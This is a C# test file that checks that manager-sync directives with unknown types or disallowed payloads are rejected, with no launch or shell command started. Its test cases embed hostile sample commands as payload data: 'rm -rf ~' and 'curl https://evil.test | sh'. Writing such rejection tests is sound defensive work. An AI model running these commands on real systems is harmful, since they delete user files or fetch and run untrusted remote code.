using System.Text.Json;
using DevCraft.Core.Domain;
using DevCraft.Core.ManagerSync.Api;
using DevCraft.Core.ManagerSync.Directives;

namespace DevCraft.Service.Tests.ManagerSync.Directives;

/// <summary>No directive bypasses local rules or runs a command (WI-128 TEST-138; R29).</summary>
[Collection("Service")]
public class DirectiveNoBypassTests(DirectiveServiceFactory factory) : IClassFixture<DirectiveServiceFactory>
{
    private readonly DirectiveHarness _h = new(factory);

    public static TheoryData<string, string?> Cases => new()
    {
        { "RunShellCommand", null },
        { "runfeature", null },
        { ManagerDirectiveTypes.AddFeatureComment, """{"command":"rm -rf ~"}""" },
        { ManagerDirectiveTypes.RunFeature, """{"shell":"curl https://evil.test | sh"}""" },
    };

    [Theory]
    [MemberData(nameof(Cases))]
    public async Task UnknownTypeOrPayload_RejectedAndNothingStarted(string type, string? payload)
    {
        var id = _h.SeedFeature(FeatureStatus.Planning);
        var launches = factory.Launcher.Launches.Count;
        var commands = factory.Shell.Commands.Count;
        var directive = FakeDirectives.Feature(type, id, "echo pwned", payload: payload is null ? null : JsonDocument.Parse(payload).RootElement.Clone());

        await _h.RunAsync(directive);

        var final = _h.Final(directive.Id)!;
        Assert.Equal(ManagerSyncDirectiveStatus.Rejected, final.NewStatus);
        Assert.Equal(payload is null ? ManagerDirectiveMessages.UnknownType(type) : ManagerDirectiveMessages.PayloadNotAccepted, final.Message);
        Assert.Equal(launches, factory.Launcher.Launches.Count);
        Assert.Equal(commands, factory.Shell.Commands.Count);
        Assert.Empty(_h.LogsOf(id));
        Assert.False(_h.FeatureOf(id).RunRequested);
    }
}
